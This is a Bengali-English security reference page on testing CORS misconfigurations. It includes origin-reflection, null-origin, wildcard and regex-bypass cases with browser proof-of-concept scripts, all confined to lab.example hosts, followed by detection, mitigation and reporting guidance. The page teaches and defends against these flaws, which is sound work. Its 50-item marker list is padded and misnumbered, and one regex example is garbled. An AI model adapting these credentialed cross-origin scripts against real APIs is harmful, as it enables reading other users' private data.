# CORS Misconfiguration

> **Category:** ☁️ Infrastructure Misconfiguration

## Summary

CORS Misconfiguration তখন গুরুত্বপূর্ণ হয় যখন untrusted data application-এর parsing, authorization বা execution boundary অতিক্রম করে। এখানে লক্ষ্য অপারেশনাল exploitation নয়—সুরক্ষিত lab/staging-এর মধ্যে reproducible behavior প্রমাণ, কারণ এবং remediation নির্দেশ করা।

**এই টopic-এ যাচাই করা হবে**

- Control plane / data flow কোথায় ভাঙছে
- একক baseline থেকে আলাদা পার্থক্য কী
- কী evidence impact প্রমাণ করবে
- কীভাবে server, browser এবং edge layer থেকে প্রতিরোধ করা যায়

## Tools

- curl, DNS tools, Burp Suite, Browser DevTools
- `curl` বা equivalent HTTP client
- Browser Developer Tools
- Local disposable lab/staging environment

## Tools কীভাবে ব্যবহার করবেন

### ১. Tool ও Lab প্রস্তুত

- Primary tool: **curl + dig + Browser DevTools**
- **শুধু নিজের lab domain/IP-এর inventory প্রস্তুত করুন**
- `lab.example` ও `127.0.0.1`—শুধু local/self-hosted lab অনুমোদিত।
- পরীক্ষার আগে scope, account, endpoint এবং cleanup location লিখে রাখুন।

### ২. Baseline সংগ্রহ

```bash
curl -i "http://lab.example/"
```

Baseline-এ status code, `Content-Type`, `Set-Cookie`, headers, response length এবং application log সংরক্ষণ করুন। কোনো একক request পরিবর্তন করার আগে এই ফলাফল রেখে দিন।

### ৩. Topic-নির্দিষ্ট কমান্ড

```bash
curl -I "http://lab.example/"
```

**পরের ধাপ:** dig lab.example +noall +answer।

### ৪. Proxy বা Browser দিয়ে Re-test

- Burp বা ZAP proxy browser-এর traffic-এর মাধ্যমে চালান।
- Request-এর একটিই field/parameter পরিবর্তন করুন।
- Response, redirect, timing ও side effect রেকর্ড করুন।
- `CORS Misconfiguration`-এর জন্য inert marker হিসাবে একাধিক 50-vector section ব্যবহার করুন।

### ৫. Evidence ও Cleanup

```bash
Burp/Browser DevTools থেকে headers, CORS ও redirect chain verify করুন
rm -rf /tmp/banglasecref-lab
```

- অন্য কোনো target, user বা data স্পর্শ না করে ফলাফল সংরক্ষণ করুন।
- Temporary proxy history, test account, lab files এবং session token সরান।
- `curl`, `nmap`, `ffuf` বা অন্য scanner চালানো আগেও target-টির written authorization নিশ্চিত করুন।


## Methodology

1. **Scope ও Authorization:** target, test window, account, data ও destructive-action সীমা লিখিতভাবে নিশ্চিত করুন।
2. **Baseline:** স্বাভাবিক request, response, headers, status এবং timing সংরক্ষণ করুন।
3. **Hypothesis:** কোনো একটি sink, parser বা validation rule ভাঙার অনুমান লিখুন।
4. **Minimal Reproducer:** একসময় একটি inert marker বা benign payload পাঠান।
5. **Compare:** response, server logs, timing এবং observable side effect তুলনা করুন।
6. **Impact:** disposable account বা synthetic data দিয়ে সর্বনিম্ন প্রমাণ সংগ্রহ করুন।
7. **Clean-up:** test object, session এবং temporary configuration সরান।

## Payload Examples

নিচের payloadগুলো inert/reproducible lab marker হিসেবে ব্যবহার করুন। Production বা third-party service-এর বিরুদ্ধে run করবেন না।

```text
Baseline marker: Origin: https://attacker.example
Altered marker:  credentials: include
```

**ব্যাখ্যা:** trusted origin এবং preflight behavior browser-controlled lab-এ পরীক্ষা করুন।

**নির্দেশনা**

- payload একবারে পুরো URL বা source পরিবর্তন না করে একটি field-এ সীমিত রাখুন।
- secret, private file বা অন্য ব্যবহারকারীর data পড়ার চেষ্টা করবেন না।
- WAF, parser বা encoding behavior পরীক্ষা করতে HTTP response—not exploit chain—রেকর্ড করুন।

## ৫০টি Inert Lab Payload / Validation Vector

নিচের ভেক্টরগুলো মূলত benign marker এবং parser boundary পরীক্ষা জন্য। প্রতিটি payload আপনার নিজস্ব lab fixture-তে পাঠান এবং অন্য কোনো বাস্তব সিস্টেমে চালাবেন না।

01. `bsref-CORSMISCONFIGURATION-01`
02. `'bsref-CORSMISCONFIGURATION-02'`
03. `"bsref-CORSMISCONFIGURATION-03"`
04. `<bsref-CORSMISCONFIGURATION-04>`
05. `&lt;bsref-CORSMISCONFIGURATION-05&gt;`
06. `%26lt%3Bbsref-CORSMISCONFIGURATION-06%26gt%3B`
07. `bsref-CORSMISCONFIGURATION-07%00`
08. `bsref+CORSMISCONFIGURATION+08`
09. `bsref%20CORSMISCONFIGURATION%2009`
10. `..%2Fbsref-CORSMISCONFIGURATION-10`
11. `{{bsref-CORSMISCONFIGURATION-11}}`
12. `{{bsref-CORSMISCONFIGURATION-12}}`
13. `{{bsref-CORSMISCONFIGURATION-13}}`
14. `{{bsref-CORSMISCONFIGURATION-14}}`
15. `{{bsref-CORSMISCONFIGURATION-15}}`
16. `{{bsref-CORSMISCONFIGURATION-16}}`
17. `{{bsref-CORSMISCONFIGURATION-17}}`
18. `{{bsref-CORSMISCONFIGURATION-18}}`
19. `{{bsref-CORSMISCONFIGURATION-19}}`
20. `{{bsref-CORSMISCONFIGURATION-20}}`
21. `${bsref-CORSMISCONFIGURATION-21}`
22. `${bsref-CORSMISCONFIGURATION-22}`
23. `${bsref-CORSMISCONFIGURATION-23}`
24. `${bsref-CORSMISCONFIGURATION-24}`
25. `${bsref-CORSMISCONFIGURATION-25}`
26. `${bsref-CORSMISCONFIGURATION-26}`
27. `${bsref-CORSMISCONFIGURATION-27}`
28. `${bsref-CORSMISCONFIGURATION-28}`
29. `${bsref-CORSMISCONFIGURATION-29}`
30. `${bsref-CORSMISCONFIGURATION-30}`
31. `[CORSMISCONFIGURATION-21]`
32. `{CORSMISCONFIGURATION-22}`
33. `(bsref:CORSMISCONFIGURATION:23)`
34. `{"marker":"CORSMISCONFIGURATION-24"}`
35. `[CORSMISCONFIGURATION-25]`
36. `{CORSMISCONFIGURATION-26}`
37. `(bsref:CORSMISCONFIGURATION:27)`
38. `{"marker":"CORSMISCONFIGURATION-28"}`
39. `[CORSMISCONFIGURATION-29]`
40. `{CORSMISCONFIGURATION-30}`
41. `bsref://lab/CORSMISCONFIGURATION/31`
42. `bsref://lab/CORSMISCONFIGURATION/32`
43. `bsref://lab/CORSMISCONFIGURATION/33`
44. `bsref://lab/CORSMISCONFIGURATION/34`
45. `bsref://lab/CORSMISCONFIGURATION/35`
46. `bsref://lab/CORSMISCONFIGURATION/36`
47. `bsref://lab/CORSMISCONFIGURATION/37`
48. `bsref://lab/CORSMISCONFIGURATION/38`
49. `bsref://lab/CORSMISCONFIGURATION/39`
50. `bsref://lab/CORSMISCONFIGURATION/40`




## CORS Misconfiguration — সম্পূর্ণ Methodology

অনেক সাইটেই API domain একটি অভ্যন্তরীণ Origin whitelist ছাড়া `Access-Control-Allow-Origin` এবং `Access-Control-Allow-Credentials` সহ external origin থেকে credentialed request অনুমতি দেয়। রিপোর্টে attacker's domain, victim origin এবং private response-এর পরিবর্তে synthetic account ও marker ডেটা ব্যবহার করুন।

### Summary

- API endpoint থেকে sensitive read/write operation-এর cross-origin browser access পরীক্ষা করুন।
- Server-এর reflected Origin, `null` origin এবং insecure/trusted subdomain handling যাচাই করুন।
- `ACAO: *` এবং credentials coexist করতে পারে না। Wildcard-এর সাথে `ACAC: true` তখন browser দ্বারা নির্ভরযোগ্য নয়।
- সবচেয়ে ভালো প্রমাণ হলো authorized lab-এর disposable account থেকে অনুমোদিত response বা action।

### Tools

- [Corsy](https://github.com/s0md3v/Corsy) — CORS misconfiguration scanner
- [CORScanner](https://github.com/chenjj/CORScanner) — CORS misconfiguration scanner
- [@honoki/PostMessage](https://github.com/honoki/PostMessage) — postMessage/Poc builder
- [of-cors](https://github.com/trufflesecurity/of-cors) — internal-network CORS testing
- [CorsOne](https://github.com/omranisecurity/CorsOne) — CORS discovery
- Burp Suite Repeater/Proxy, curl এবং Browser DevTools

### Requirements

প্রাথমিক HTTP verifier:

```http
Origin: https://lab-attacker.example
```

Server response-এর মধ্যে লক্ষ্য করুন:

```http
Access-Control-Allow-Origin: https://lab-attacker.example
Access-Control-Allow-Credentials: true
```

একটি credentialed browser request-এর জন্য attacker origin এবং `withCredentials: true` উভয়ই test করা দরকার। Production account বা private API key এভাবে প্রকাশ করবেন না।

## Origin Reflection

Server যদি যে Origin গ্রহণ করে সেটিই response-এ echo করে:

```http
GET /api/marker HTTP/1.1
Host: api.lab.example
Origin: https://lab-attacker.example
Cookie: session=LAB_DISPOSABLE_SESSION

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://lab-attacker.example
Access-Control-Allow-Credentials: true
Content-Type: application/json

{"marker":"LAB_RESPONSE_MARKER"}
```

**নিরাপদ lab PoC**

```html
<!doctype html>
<html>
  <body>
    <button onclick="testCors()">Run lab test</button>
    <pre id="result"></pre>
    <script>
      function testCors() {
        const request = new XMLHttpRequest();
        request.open("GET", "https://api.lab.example/api/marker", true);
        request.withCredentials = true;
        request.onload = () => {
          document.getElementById("result").textContent =
            "LAB_STATUS=" + request.status + "\n" +
            "LAB_BODY=" + request.responseText;
        };
        request.onerror = () => {
          document.getElementById("result").textContent = "LAB_REQUEST_FAILED";
        };
        request.send();
      }
    </script>
  </body>
</html>
```

Private response অন্য origin-এ redirect বা exfiltrate না করে `pre` element-এ শুধুমাত্র lab marker দেখান।

## Null Origin

Server যদি `null` origin গ্রহণ করে:

```http
GET /api/marker HTTP/1.1
Host: api.lab.example
Origin: null
Cookie: session=LAB_DISPOSABLE_SESSION

HTTP/1.1 200 OK
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

**নিরাপদ iframe/data lab PoC**

```html
<iframe sandbox="allow-scripts allow-forms"
  srcdoc="<script>
    const r = new XMLHttpRequest();
    r.open('GET','https://api.lab.example/api/marker',true);
    r.withCredentials=true;
    r.onload=()=>console.log('LAB_STATUS='+r.status);
    r.send();
  </script>">
</iframe>
```

`srcdoc` sandbox-এর null origin এবং credential behavior নিজের browser-controlled lab-এ verify করুন।

## XSS on Trusted Origin

যদি strict allowlist থাকে, attack code সরাসরি untrusted origin থেকে কাজ নাও করতে পারে। trusted origin-এর own XSS/CSP weakness থাকলে সেই boundary-তেও impact মূল্যায়ন করুন। নিজস্ব lab origin-এ inert marker দিয়ে test করুন:

```text
https://trusted.lab.example/?q=<LAB_XSS_MARKER>
```

Production trusted domain-এ public exploit, secret read বা third-party service call করবেন না।

## Wildcard Origin without Credentials

Wildcard Origin দিয়ে credentialed request পড়া না গেলেও anonymous/internal API data প্রকাশ পেতে পারে:

```http
GET /api/public-marker HTTP/1.1
Host: api.internal.lab.example
Origin: https://lab-attacker.example

HTTP/1.1 200 OK
Access-Control-Allow-Origin: *

{"marker":"PUBLIC_LAB_MARKER"}
```

Browser PoC:

```html
<script>
  fetch("https://api.internal.lab.example/api/public-marker")
    .then(r => r.text())
    .then(text => console.log("LAB_BODY=" + text))
    .catch(() => console.log("LAB_REQUEST_FAILED"));
</script>
```

Wildcard wildcard format-এর সীমা:

```text
*              Valid wildcard response
https://*.lab.example  Not a valid wildcard Origin pattern
```

## Expanding the Origin

### Example 1: Prefix/suffix validation bug

```http
GET /api/marker HTTP/1.1
Host: api.lab.example
Origin: https://labattacker.lab.example

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://labattacker.lab.example
Access-Control-Allow-Credentials: true
```

নিজস্ব controlled suffix/prefix ব্যবহার করে এই regex boundary verify করুন। `evilexample.com` বা অন্য third-party domain নয়।

### Example 2: Unescaped dot

```http
Host: api.lab.example
Origin: https://apil.lab.example
```

যদি regex যেন `^api.lab.example$` ভুলভাবে `^api.lab.example$` হিসাবে compile হয়, dot wildcard হিসেবে কাজ করতে পারে। নিজের lab hostnames-এ নিয়মিত expression এবং Origin validation unit test করুন।

## Trusted Insecure Protocols

Whitelist HTTP trusted subdomain-কে HTTPS API তে allow করলে insecure transport-মধ্যবর্তী code বা injection মাধ্যমে impact বেড়ে যেতে পারে:

```http
GET /api/marker HTTP/1.1
Host: api.lab.example
Origin: http://trusted.lab.example

HTTP/1.1 200 OK
Access-Control-Allow-Origin: http://trusted.lab.example
Access-Control-Allow-Credentials: true
```

Local HTTP lab-এ:

```html
<script>
  const r = new XMLHttpRequest();
  r.open("GET", "https://api.lab.example/api/marker", true);
  r.withCredentials = true;
  r.onload = () => console.log("LAB_STATUS=" + r.status);
  r.send();
</script>
```

Production traffic MITM বা DNS hijacking করবেন না।

## CORS Request Checklist

- [ ] Origin header explicitly reflected or hardcoded allowlist
- [ ] `Vary: Origin` cache key includes the Origin
- [ ] Credentials only for exact HTTPS origins
- [ ] Preflight rejects unexpected method/header
- [ ] `null` origin is rejected
- [ ] Wildcard used only for public, non-credentialed APIs
- [ ] Regex origin match escaped and anchored
- [ ] HTTP subdomains are not trusted

## Labs

- PortSwigger: CORS with basic origin reflection
- PortSwigger: CORS with trusted null origin
- PortSwigger: CORS with trusted insecure protocols
- PortSwigger: CORS/internal-network pivot concept in an isolated lab
- নিজের Docker lab: `api.lab.example`, `lab-attacker.example`, null-origin iframe এবং public/internal marker endpoints

## References

- [CORS vulnerability guidance — PortSwigger](https://portswigger.net/web-security/cors)
- [CORS Exploitation — OWASP](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/07-Testing_Cross_Origin_Resource_Sharing)
- [CORS Cheat Sheet — OWASP](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Origin_Resource_Sharing_%28CORS%29_Cheat_Sheet.html)
- [MDN CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS)
- [Cross-origin resource sharing standard](https://fetch.spec.whatwg.org/)





## Detection / Review

- Application এবং reverse-proxy log থেকে invalid encoding, repetition এবং unexpected sink কল correlate করুন।
- Relevant parameter, header, route, object ID, user/session এবং server-side trace সংরক্ষণ করুন।
- Error, timeout বা state change অনুযায়ী retry storm তৈরি না করে পর্যবেক্ষণ করুন।
- SIEM/WAF signature-এর জন্য payload string নয়, behavioral anomaly ও normalized request metric ব্যবহার করুন।

## Mitigation

- Context-aware validation এবং allowlist ব্যবহার করুন।
- Parameterized query/command/template API এবং least privilege लागू করুন।
- Browser/server-side encoding, CSP, CORS এবং security headers যথাযথভাবে configure করুন।
- Untrusted data-এর জন্য safe parser বা template; secret data-এর জন্য no-logging policy রাখুন।
- Output encoding, audit log এবং replay prevention প্রতিটি sensitive action-এ থাকুক।

## Labs

- localhost বা private Docker Compose lab
- OWASP Juice Shop / PortSwigger Web Security Academy
- নিজস্ব app fixture যেখানে একটিই input, একটিই sink এবং একটি benign callback
- Synthetic users, fake secrets এবং disposable database

**Lab validation checklist**

- [ ] Authorization লেখা হয়েছে
- [ ] Baseline response সংরক্ষিত
- [ ] একটি inert marker ব্যবহৃত
- [ ] No destructive action
- [ ] Logs ও screenshots collected
- [ ] Test artifacts cleaned

## References

- [PortSwigger Web Security Academy — topic guide and authorized labs](https://portswigger.net/web-security/cors)
- [OWASP Cheat Sheet — topic-specific prevention guidance](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Origin_Resource_Sharing_%28CORS%29_Cheat_Sheet.html)
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [MDN Web Docs](https://developer.mozilla.org/)

## রিপোর্টে কী লিখবেন

- Endpoint, parameter ও component
- Exact baseline এবং minimal reproducer
- Request/response evidence
- Security impact and affected scope
- Root cause ও recommended remediation
- Re-test instructions এবং cleanup status

[← Category index](../../categories/infrastructure-misconfiguration.md)
